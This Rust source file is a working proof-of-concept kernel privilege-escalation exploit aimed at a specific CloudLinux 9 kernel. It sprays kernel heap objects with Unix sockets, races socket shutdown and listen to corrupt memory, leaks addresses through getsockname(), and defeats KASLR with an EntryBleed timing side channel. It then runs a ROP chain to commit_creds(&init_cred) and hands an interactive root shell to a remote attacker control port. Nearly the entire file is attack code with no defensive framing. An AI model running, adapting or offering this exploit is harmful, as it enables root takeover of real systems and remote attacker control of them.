// AtzmaitKizuna PoC — target side. Runs as an unprivileged user on CloudLinux 9.
// Connects to the attacker control port, sprays kmalloc-96, races shutdown/listen,
// leaks via getsockname() and pivots a pipe_buffer into commit_creds(&init_cred).
#![allow(non_camel_case_types)]
use std::os::raw::{c_char, c_int, c_long, c_ulong, c_void};
use std::sync::atomic::{AtomicBool, AtomicI32, Ordering::Relaxed};
use std::thread;
use std::time::Duration;

#[repr(C)] struct SockaddrIn { sin_family: u16, sin_port: u16, sin_addr: u32, sin_zero: [u8; 8] }
#[repr(C)] struct SockaddrIn6 { sin6_family: u16, sin6_port: u16, sin6_flowinfo: u32, sin6_addr: [u8; 16], sin6_scope_id: u32 }
#[repr(C)] struct SockaddrUn { sun_family: u16, sun_path: [u8; 108] }
#[repr(C)] struct SockFilter { code: u16, jt: u8, jf: u8, k: u32 }
#[repr(C)] struct SockFprog { len: u16, filter: *const SockFilter }
#[repr(C)] struct RLimit { cur: u64, max: u64 }

extern "C" {
    fn socket(domain: c_int, ty: c_int, protocol: c_int) -> c_int;
    fn bind(fd: c_int, addr: *const c_void, len: u32) -> c_int;
    fn connect(fd: c_int, addr: *const c_void, len: u32) -> c_int;
    fn listen(fd: c_int, backlog: c_int) -> c_int;
    fn accept(fd: c_int, addr: *mut c_void, len: *mut u32) -> c_int;
    fn setsockopt(fd: c_int, level: c_int, opt: c_int, val: *const c_void, len: u32) -> c_int;
    fn getsockname(fd: c_int, addr: *mut c_void, len: *mut u32) -> c_int;
    fn shutdown(fd: c_int, how: c_int) -> c_int;
    fn close(fd: c_int) -> c_int;
    fn read(fd: c_int, buf: *mut c_void, n: usize) -> isize;
    fn write(fd: c_int, buf: *const c_void, n: usize) -> isize;
    fn dup2(oldfd: c_int, newfd: c_int) -> c_int;
    fn pipe(fds: *mut c_int) -> c_int;
    fn fcntl(fd: c_int, cmd: c_int, arg: c_int) -> c_int;
    fn setrlimit(res: c_int, rl: *const RLimit) -> c_int;
    fn sched_setaffinity(pid: c_int, size: usize, mask: *const c_ulong) -> c_int;
    fn msgget(key: c_int, flags: c_int) -> c_int;
    fn msgsnd(q: c_int, msg: *const c_void, sz: usize, flg: c_int) -> c_int;
    fn msgrcv(q: c_int, msg: *mut c_void, sz: usize, typ: c_long, flg: c_int) -> isize;
    fn getuid() -> u32;
    fn geteuid() -> u32;
    fn setuid(u: u32) -> c_int;
    fn getpid() -> c_int;
    fn execl(path: *const c_char, arg0: *const c_char, ...) -> c_int;
    fn inet_pton(af: c_int, src: *const c_char, dst: *mut c_void) -> c_int;
}

const AF_UNIX: c_int = 1;
const AF_INET: c_int = 2;
const AF_INET6: c_int = 10;
const SOCK_DGRAM: c_int = 2;
const SOCK_STREAM: c_int = 1;
const SOCK_CLOEXEC: c_int = 0x80000;
const SOL_SOCKET: c_int = 1;
const SO_REUSEADDR: c_int = 2;
const SO_REUSEPORT: c_int = 15;
const IPPROTO_IPV6: c_int = 41;
const IPV6_V6ONLY: c_int = 26;
const SO_ATTACH_REUSEPORT_CBPF: c_int = 51;
const F_SETPIPE_SZ: c_int = 1031;
const RLIMIT_NOFILE: c_int = 7;
const IPC_PRIVATE: c_int = 0;
const IPC_CREAT: c_int = 0o1000;
const MAXSOCKS: usize = 8192;

static VICTIM: AtomicI32 = AtomicI32::new(-1);
static STOP: AtomicBool = AtomicBool::new(false);
static GO: AtomicBool = AtomicBool::new(false);

static mut USER_CS: u64 = 0;
static mut USER_SS: u64 = 0;
static mut USER_RFLAGS: u64 = 0;
static mut USER_SP: u64 = 0;
static mut KSLIDE: u64 = 0;
static mut CTL: c_int = -1;

// _stext on 5.14.0-741.22.1.el9_9.x86_64. Every symbol/gadget below is stored
// as an offset from this base; override any of them at build time (see Makefile).
const KBASE: u64 = 0xffffffff81000000;

const fn parse_hex(b: &[u8]) -> u64 {
    let mut v: u64 = 0;
    let mut i = 0;
    while i < b.len() {
        let c = b[i];
        let d: u8 = if c >= b'0' && c <= b'9' { c - b'0' }
            else if c >= b'a' && c <= b'f' { c - b'a' + 10 }
            else if c >= b'A' && c <= b'F' { c - b'A' + 10 }
            else { 0 };
        v = (v << 4) | d as u64;
        i += 1;
    }
    v
}

const fn off(s: Option<&str>, def: u64) -> u64 {
    match s {
        Some(x) => if x.len() == 0 { def } else { parse_hex(x.as_bytes()) },
        None => def,
    }
}

const OFF_ENTRY_PAGE: u64 = off(option_env!("OFF_ENTRY_PAGE"), 0xe00000);
const OFF_PIVOT: u64 = off(option_env!("OFF_PIVOT"), 0x9c8ca9);
const OFF_PIVOT2: u64 = off(option_env!("OFF_PIVOT2"), 0xe010c1);
const OFF_POP_RDI: u64 = off(option_env!("OFF_POP_RDI"), 0xa0e10);
const OFF_INIT_CRED: u64 = off(option_env!("OFF_INIT_CRED"), 0x1e5bae0);
const OFF_COMMIT_CREDS: u64 = off(option_env!("OFF_COMMIT_CREDS"), 0x153580);
const OFF_POP_RSP: u64 = off(option_env!("OFF_POP_RSP"), 0x8408);

fn ksym(a: u64) -> u64 { unsafe { a.wrapping_add(KSLIDE) } }

fn pin_cpu(cpu: usize) { let mut mask = [0u64; 16]; mask[cpu/64] |= 1u64 << (cpu%64); unsafe { sched_setaffinity(0, 128, mask.as_ptr()); } }

#[inline(always)]
fn rdtsc_begin() -> u64 {
    let lo: u32; let hi: u32;
    unsafe { core::arch::asm!("mfence", "rdtsc", out("eax") lo, out("edx") hi, options(nostack, preserves_flags)); }
    ((hi as u64) << 32) | lo as u64
}

#[inline(always)]
fn rdtsc_end() -> u64 {
    let lo: u32; let hi: u32; let aux: u32;
    unsafe { core::arch::asm!("rdtscp", "mfence", out("eax") lo, out("edx") hi, out("ecx") aux, options(nostack, preserves_flags)); }
    let _ = aux;
    ((hi as u64) << 32) | lo as u64
}

#[inline(always)]
fn prefetch_time(addr: u64) -> u64 {
    let t0 = rdtsc_begin();
    unsafe { core::arch::asm!("prefetchnta [{0}]", in(reg) addr, options(nostack, preserves_flags)); }
    rdtsc_end().wrapping_sub(t0)
}

#[inline(always)]
fn syscall_getpid_timing() {
    let mut rax: u64 = 39; // __NR_getpid
    unsafe {
        core::arch::asm!("syscall", inout("rax") rax, out("rcx") _, out("r11") _, options(nostack));
    }
    let _ = rax;
}

// EntryBleed: the entry text page is the first mapped kernel text page touched
// by a syscall. Its prefetch timing identifies the KASLR base without privilege.
fn entrybleed_scan() -> u64 {
    const REPS: usize = 64;
    let mut best: u64 = 0;
    let mut best_t: u64 = u64::MAX;
    let mut base: u64 = 0xffffffff80000000;
    while base < 0xffffffffc0000000 {
        let mut samples = [0u64; REPS];
        for sample in &mut samples {
            syscall_getpid_timing();
            *sample = prefetch_time(base);
        }
        samples.sort_unstable();
        let median_t = samples[REPS / 2];
        if median_t < best_t { best_t = median_t; best = base; }
        base = base.wrapping_add(0x200000);
    }
    best
}

fn entrybleed_slide() -> (u64, u64) {
    const MAX_ROUNDS: usize = 15;
    let mut votes = [0u8; 512];
    let mut idx = 0usize;
    for _ in 0..MAX_ROUNDS {
        let b = entrybleed_scan();
        let vi = ((b.wrapping_sub(0xffffffff80000000)) >> 21) as usize;
        if vi < votes.len() { votes[vi] += 1; }
        for i in 1..votes.len() {
            if votes[i] > votes[idx] { idx = i; }
        }
        if votes[idx] >= 4 { break; }
    }
    let best = 0xffffffff80000000u64.wrapping_add((idx as u64) << 21);
    // entry_SYSCALL_64 is 0xe00000 bytes above _stext in this kernel.
    let slide = best.wrapping_sub(OFF_ENTRY_PAGE).wrapping_sub(KBASE);
    (slide, votes[idx] as u64)
}

fn save_state() {
    unsafe {
        let cs: u16; let ss: u16; let fl: u64; let sp: u64;
        core::arch::asm!("mov {0:x}, cs", out(reg) cs);
        core::arch::asm!("mov {0:x}, ss", out(reg) ss);
        core::arch::asm!("pushfq; pop {}", out(reg) fl);
        core::arch::asm!("mov {}, rsp", out(reg) sp);
        USER_CS = cs as u64; USER_SS = ss as u64; USER_RFLAGS = fl; USER_SP = sp;
    }
}

extern "C" fn win() -> ! {
    let u = unsafe { getuid() }; let e = unsafe { geteuid() };
    log(&format!("WIN uid={} euid={}", u, e));
    unsafe {
        setuid(0);
        let ctl = CTL;
        dup2(ctl, 0); dup2(ctl, 1); dup2(ctl, 2);
        execl(b"/bin/sh\0".as_ptr() as *const c_char, b"sh\0".as_ptr() as *const c_char, b"-i\0".as_ptr() as *const c_char, core::ptr::null::<c_char>());
    }
    loop {}
}

fn make_unix_sock(idx: i32) -> c_int {
    let fd = unsafe { socket(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0) };
    if fd < 0 { return -1; }
    let mut sun = SockaddrUn { sun_family: AF_UNIX as u16, sun_path: [0u8; 108] };
    for i in 1..86 { sun.sun_path[i] = (0x40 + ((idx.wrapping_mul(7) + (i as i32)*13) & 0x3f)) as u8; }
    let b = idx.to_le_bytes(); sun.sun_path[1..5].copy_from_slice(&b);
    let salt = ((std::time::SystemTime::now().duration_since(std::time::UNIX_EPOCH).unwrap().subsec_nanos() ^ (unsafe { getpid() } as u32)) as u32).to_le_bytes(); sun.sun_path[80..84].copy_from_slice(&salt);
    if unsafe { bind(fd, &sun as *const _ as *const c_void, 88) } != 0 { unsafe { close(fd); } return -1; }
    fd
}

fn bind4(fd: c_int, ip: &str, port: u16) -> c_int {
    let mut a = SockaddrIn { sin_family: AF_INET as u16, sin_port: port.to_be(), sin_addr: 0, sin_zero: [0;8] };
    let s = std::ffi::CString::new(ip).unwrap();
    unsafe { inet_pton(AF_INET, s.as_ptr(), &mut a.sin_addr as *mut _ as *mut c_void); }
    unsafe { bind(fd, &a as *const _ as *const c_void, 16) }
}
fn bind6(fd: c_int, ip: &str, port: u16) -> c_int {
    let mut a = SockaddrIn6 { sin6_family: AF_INET6 as u16, sin6_port: port.to_be(), sin6_flowinfo: 0, sin6_addr: [0;16], sin6_scope_id: 0 };
    let s = std::ffi::CString::new(ip).unwrap();
    unsafe { inet_pton(AF_INET6, s.as_ptr(), a.sin6_addr.as_mut_ptr() as *mut c_void); }
    unsafe { bind(fd, &a as *const _ as *const c_void, 28) }
}
fn conn6(fd: c_int, ip: &str, port: u16) -> c_int {
    let mut a = SockaddrIn6 { sin6_family: AF_INET6 as u16, sin6_port: port.to_be(), sin6_flowinfo: 0, sin6_addr: [0;16], sin6_scope_id: 0 };
    let s = std::ffi::CString::new(ip).unwrap();
    unsafe { inet_pton(AF_INET6, s.as_ptr(), a.sin6_addr.as_mut_ptr() as *mut c_void); }
    unsafe { connect(fd, &a as *const _ as *const c_void, 28) }
}

fn ctl_open(host: &str, port: u16) {
    let mut a = SockaddrIn { sin_family: AF_INET as u16, sin_port: port.to_be(), sin_addr: 0, sin_zero: [0;8] };
    let s = std::ffi::CString::new(host).unwrap();
    unsafe { inet_pton(AF_INET, s.as_ptr(), &mut a.sin_addr as *mut _ as *mut c_void); }
    loop {
        let fd = unsafe { socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0) };
        let rc = unsafe { connect(fd, &a as *const _ as *const c_void, 16) };
        if rc == 0 { unsafe { CTL = fd; } return; }
        unsafe { close(fd); }
        thread::sleep(Duration::from_millis(100));
    }
}
fn ctl_cmd(cmd: &str) {
    let fd = unsafe { CTL };
    unsafe { write(fd, cmd.as_ptr() as *const c_void, cmd.len()); }
    let mut buf = [0u8; 512]; let mut n = 0usize;
    while n < 500 {
        let r = unsafe { read(fd, buf.as_mut_ptr().add(n) as *mut c_void, 500-n) };
        if r <= 0 { break; }
        n += r as usize;
        if buf[..n].contains(&b'\n') { break; }
    }
}

fn log(s: &str) {
    let fd = unsafe { CTL };
    let m = format!("LOG {}\n", s);
    unsafe { write(fd, m.as_ptr() as *const c_void, m.len()); }
}

fn ctl_read_line() -> String {
    let fd = unsafe { CTL };
    let mut buf = [0u8; 256]; let mut n = 0usize;
    while n < 250 {
        let r = unsafe { read(fd, buf.as_mut_ptr().add(n) as *mut c_void, 1) };
        if r <= 0 { break; }
        n += 1;
        if buf[n-1] == b'\n' { break; }
    }
    String::from_utf8_lossy(&buf[..n]).trim().to_string()
}

fn reexec() -> ! {
    use std::os::unix::process::CommandExt;
    // CTL is SOCK_CLOEXEC, so a successful exec closes it; keep it open on
    // failure so the error below can still be reported to the attacker.
    let exe = std::env::current_exe().unwrap();
    let args: Vec<String> = std::env::args().skip(1).collect();
    let e = std::process::Command::new(exe).args(args).exec();
    log(&format!("reexec failed: {}", e));
    std::process::exit(3);
}

fn racer() {
    pin_cpu(0);
    while !STOP.load(Relaxed) {
        if !GO.load(Relaxed) { thread::yield_now(); continue; }
        let v = VICTIM.load(Relaxed);
        unsafe { shutdown(v, 2); listen(v, 1); }
    }
}

fn main() {
    let args: Vec<String> = std::env::args().collect();
    let host = if args.len() > 1 { args[1].clone() } else { "127.0.0.1".to_string() };
    let local4 = if args.len() > 2 { args[2].clone() } else { "10.0.2.15".to_string() };
    let mut v: u16 = if args.len() > 3 { args[3].parse().unwrap_or(49100) } else { 49100 };
    let mut p: u16 = if args.len() > 4 { args[4].parse().unwrap_or(49101) } else { 49101 };
    let ctl_port: u16 = if args.len() > 5 { args[5].parse().unwrap_or(60000) } else { 60000 };
    let argv_slide: u64 = if args.len() > 6 { u64::from_str_radix(args[6].trim_start_matches("0x"), 16).unwrap_or(0) } else { 0 };
    unsafe { KSLIDE = argv_slide; }
    pin_cpu(0);
    ctl_open(&host, ctl_port);
    log(&format!("connected {}:{} waiting for attacker", host, ctl_port));
    let mut n_socks: usize = 3000; let mut n_fresh: usize = 64; let mut n_fill: usize = 42;
    let mut h1: usize = 100; let mut ms1: u64 = 3000; let mut h2: usize = 160; let mut ms2: u64 = 20000;
    let pl = ctl_read_line();
    for tok in pl.split_whitespace() {
        if let Some(x) = tok.strip_prefix("nsocks=") { n_socks = x.parse().unwrap_or(3000); }
        if let Some(x) = tok.strip_prefix("fresh=") { n_fresh = x.parse().unwrap_or(64); }
        if let Some(x) = tok.strip_prefix("fill=") { n_fill = x.parse().unwrap_or(42); }
        if let Some(x) = tok.strip_prefix("v=") { v = x.parse().unwrap_or(v); }
        if let Some(x) = tok.strip_prefix("p=") { p = x.parse().unwrap_or(p); }
        if let Some(x) = tok.strip_prefix("h1=") { h1 = x.parse().unwrap_or(h1); }
        if let Some(x) = tok.strip_prefix("ms1=") { ms1 = x.parse().unwrap_or(ms1); }
        if let Some(x) = tok.strip_prefix("h2=") { h2 = x.parse().unwrap_or(h2); }
        if let Some(x) = tok.strip_prefix("ms2=") { ms2 = x.parse().unwrap_or(ms2); }
        if let Some(x) = tok.strip_prefix("slide=") {
            let supplied = u64::from_str_radix(x.trim_start_matches("0x"), 16).unwrap_or(0);
            if unsafe { KSLIDE } == 0 && supplied != 0 { unsafe { KSLIDE = supplied; } }
        }
    }
    let slide_source = if unsafe { KSLIDE } == 0 {
        let (slide, votes) = entrybleed_slide();
        unsafe { KSLIDE = slide; }
        format!("entrybleed votes={}", votes)
    } else if argv_slide != 0 {
        "target".to_string()
    } else {
        "attacker".to_string()
    };
    save_state();
    log(&format!("slide={:x} source={} cs={:x} ss={:x} rsp={:x} win={:p}", unsafe { KSLIDE }, slide_source, unsafe { USER_CS }, unsafe { USER_SS }, unsafe { USER_SP }, win as *const ()));
    log(&format!("params: {}", pl));
    let rl = RLimit { cur: 4096, max: 4096 };
    unsafe { setrlimit(RLIMIT_NOFILE, &rl); }
    let mut ufds = vec![-1i32; MAXSOCKS];
    let mut nsocks = 0usize;
    for i in 0..n_socks { let fd = make_unix_sock(i as i32); if fd < 0 { break; } ufds[nsocks] = fd; nsocks += 1; }
    log(&format!("sockets={}", nsocks));
    let one: c_int = 1;
    let mapped = format!("::ffff:{}", local4);
    let l = unsafe { socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0) };
    unsafe { setsockopt(l, SOL_SOCKET, SO_REUSEADDR, &one as *const _ as *const c_void, 4); }
    if bind4(l, &local4, p) != 0 || unsafe { listen(l, 8) } != 0 { log("listener4 fail"); reexec(); }
    let s = unsafe { socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0) };
    unsafe { setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &one as *const _ as *const c_void, 4); setsockopt(s, SOL_SOCKET, SO_REUSEPORT, &one as *const _ as *const c_void, 4); setsockopt(s, IPPROTO_IPV6, IPV6_V6ONLY, &0i32 as *const _ as *const c_void, 4); }
    if conn6(s, &mapped, p) != 0 { log("mapped fail"); reexec(); }
    let a = unsafe { accept(l, core::ptr::null_mut(), core::ptr::null_mut()) };
    let un = SockaddrIn6 { sin6_family: 0, sin6_port: 0, sin6_flowinfo: 0, sin6_addr: [0;16], sin6_scope_id: 0 };
    unsafe { connect(s, &un as *const _ as *const c_void, 28); if a >= 0 { close(a); } close(l); }
    let keeper = unsafe { socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0) };
    unsafe { setsockopt(keeper, SOL_SOCKET, SO_REUSEADDR, &one as *const _ as *const c_void, 4); setsockopt(keeper, SOL_SOCKET, SO_REUSEPORT, &one as *const _ as *const c_void, 4); setsockopt(keeper, IPPROTO_IPV6, IPV6_V6ONLY, &0i32 as *const _ as *const c_void, 4); }
    if bind6(keeper, "::", v) != 0 || unsafe { listen(keeper, 1) } != 0 { log("keeper fail"); reexec(); }
    if bind6(s, "::", v) != 0 || unsafe { listen(s, 1) } != 0 { log("listen fail"); reexec(); }
    let insn = SockFilter { code: 0x06, jt: 0, jf: 0, k: 1 };
    let prog = SockFprog { len: 1, filter: &insn as *const _ };
    unsafe { setsockopt(keeper, SOL_SOCKET, SO_ATTACH_REUSEPORT_CBPF, &prog as *const _ as *const c_void, 16); }
    ctl_cmd(&format!("INIT {} {}\n", v, p));
    VICTIM.store(s, Relaxed);
    STOP.store(false, Relaxed); GO.store(false, Relaxed);
    let th = thread::spawn(racer);
    thread::sleep(Duration::from_millis(20));
    for _ in 0..n_fresh { if nsocks < MAXSOCKS { let fd = make_unix_sock(nsocks as i32); if fd < 0 { break; } ufds[nsocks] = fd; nsocks += 1; } }
    let batch_last = if nsocks > 0 { nsocks - 1 } else { 0 };
    for _ in 0..n_fill { if nsocks < MAXSOCKS { let fd = make_unix_sock(nsocks as i32); if fd < 0 { break; } ufds[nsocks] = fd; nsocks += 1; } }
    if nsocks > 0 { unsafe { close(ufds[batch_last]); } ufds[batch_last] = -1; }
    let mut bad: i32 = -1; let mut badbuf = [0u8; 256];
    GO.store(true, Relaxed);
    ctl_cmd(&format!("FLOOD {} {} -\n", h1, ms1));
    GO.store(false, Relaxed);
    for i in 0..nsocks {
        if ufds[i] < 0 { continue; }
        let mut rb = [0u8; 256]; let mut rl: u32 = 256;
        if unsafe { getsockname(ufds[i], rb.as_mut_ptr() as *mut c_void, &mut rl) } == 0 && rl > 88 {
            log(&format!("CORRUPT sock={} len={}", i, rl));
            if bad < 0 { bad = i as i32; badbuf = rb; }
        }
    }
    if bad >= 0 {
        let b = bad as usize;
        let nref = u32::from_le_bytes(badbuf[88..92].try_into().unwrap());
        let nlen = u32::from_le_bytes(badbuf[92..96].try_into().unwrap());
        let good = nref >= 1 && nref < 100 && nlen == 88 && badbuf[96] == 1 && badbuf[97] == 0;
        log(&format!("neigh ref={} len={} fam={:02x}{:02x} good={}", nref, nlen, badbuf[96], badbuf[97], good as i32));
        if !good { log("BADNEIGH"); reexec(); }
        let t2idx = u32::from_le_bytes(badbuf[99..103].try_into().unwrap()) as usize;
        if t2idx < nsocks && ufds[t2idx] >= 0 {
            let q = unsafe { msgget(IPC_PRIVATE, IPC_CREAT | 0o600) };
            let mut mb = [0u8; 56]; mb[0..8].copy_from_slice(&1i64.to_le_bytes());
            let ops = ksym(KBASE + OFF_PIVOT).to_le_bytes();
            mb[8..16].copy_from_slice(&ops);
            let mut sent = 0usize;
            if q >= 0 && unsafe { msgsnd(q, mb.as_ptr() as *const c_void, 48, 0) } == 0 { sent += 1; }
            unsafe { close(ufds[t2idx]); } ufds[t2idx] = -1;
            let mut landed = false; let mut qaddr: u64 = 0; let mut caddr: u64 = 0;
            for _ in 0..300 {
                if q < 0 || unsafe { msgsnd(q, mb.as_ptr() as *const c_void, 48, 0) } != 0 { break; }
                sent += 1;
                let mut rb = [0u8; 256]; let mut rl: u32 = 256;
                if unsafe { getsockname(ufds[b], rb.as_mut_ptr() as *mut c_void, &mut rl) } == 0 {
                    let mts = u64::from_le_bytes(rb[112..120].try_into().unwrap());
                    let mty = u64::from_le_bytes(rb[104..112].try_into().unwrap());
                    if mts == 48 && mty == 1 { landed = true; qaddr = u64::from_le_bytes(rb[96..104].try_into().unwrap()); break; }
                }
            }
            log(&format!("landed={} sent={} qaddr={:016x}", landed as i32, sent, qaddr));
            if landed {
                let mut mc = [0u8; 264]; mc[0..8].copy_from_slice(&1i64.to_le_bytes());
                let ct0 = ksym(KBASE + OFF_PIVOT).to_le_bytes(); mc[8..16].copy_from_slice(&ct0);
                let ct1 = ksym(KBASE + OFF_PIVOT2).to_le_bytes(); mc[16..24].copy_from_slice(&ct1);
                let w = (win as *const () as usize as u64).to_le_bytes(); mc[8+18*8..8+19*8].copy_from_slice(&w);
                let cs = unsafe { USER_CS }.to_le_bytes(); mc[8+19*8..8+20*8].copy_from_slice(&cs);
                let fl = unsafe { USER_RFLAGS }.to_le_bytes(); mc[8+20*8..8+21*8].copy_from_slice(&fl);
                let sp = unsafe { USER_SP }.to_le_bytes(); mc[8+21*8..8+22*8].copy_from_slice(&sp);
                let ss = unsafe { USER_SS }.to_le_bytes(); mc[8+22*8..8+23*8].copy_from_slice(&ss);
                let r2 = unsafe { msgsnd(q, mc.as_ptr() as *const c_void, 256, 0) };
                let mut rb = [0u8; 256]; let mut rl: u32 = 256;
                if unsafe { getsockname(ufds[b], rb.as_mut_ptr() as *mut c_void, &mut rl) } == 0 { caddr = u64::from_le_bytes(rb[88..96].try_into().unwrap()); }
                log(&format!("C sent={} caddr={:016x}", r2, caddr));
                let mut rmb = [0u8; 56];
                for _ in 0..sent { unsafe { msgrcv(q, rmb.as_mut_ptr() as *mut c_void, 48, 0, 0); } }
                let mut pfd = [0i32; 2]; unsafe { pipe(pfd.as_mut_ptr()); fcntl(pfd[1], F_SETPIPE_SZ, 8192); write(pfd[1], b"X".as_ptr() as *const c_void, 1); }
                let mut rb = [0u8; 256]; let mut rl: u32 = 256;
                if unsafe { getsockname(ufds[b], rb.as_mut_ptr() as *mut c_void, &mut rl) } == 0 {
                    log(&format!("STAGE3 page={:016x} len={} ops={:016x}", u64::from_le_bytes(rb[88..96].try_into().unwrap()), u32::from_le_bytes(rb[100..104].try_into().unwrap()), u64::from_le_bytes(rb[104..112].try_into().unwrap())));
                }
                unsafe { close(ufds[b]); } ufds[b] = -1;
                let mut s4 = [0u8; 96];
                s4[12..16].copy_from_slice(&1u32.to_le_bytes());
                s4[16..24].copy_from_slice(&(caddr + 48).to_le_bytes());
                s4[40..48].copy_from_slice(&ksym(KBASE + OFF_POP_RDI).to_le_bytes());
                s4[48..56].copy_from_slice(&ksym(KBASE + OFF_INIT_CRED).to_le_bytes());
                s4[56..64].copy_from_slice(&ksym(KBASE + OFF_COMMIT_CREDS).to_le_bytes());
                s4[64..72].copy_from_slice(&ksym(KBASE + OFF_POP_RSP).to_le_bytes());
                s4[72..80].copy_from_slice(&(caddr + 56).to_le_bytes());
                let mut cmd = format!("FLOOD {} {} ", h2, ms2);
                for x in s4.iter() { cmd.push_str(&format!("{:02x}", x)); }
                cmd.push('\n');
                GO.store(true, Relaxed);
                ctl_cmd(&cmd);
                STOP.store(true, Relaxed);
                th.join().unwrap();
                let mut ch = 0u8;
                unsafe { read(pfd[0], &mut ch as *mut u8 as *mut c_void, 1); }
            }
        }
    }
    log("done");
    reexec();
}
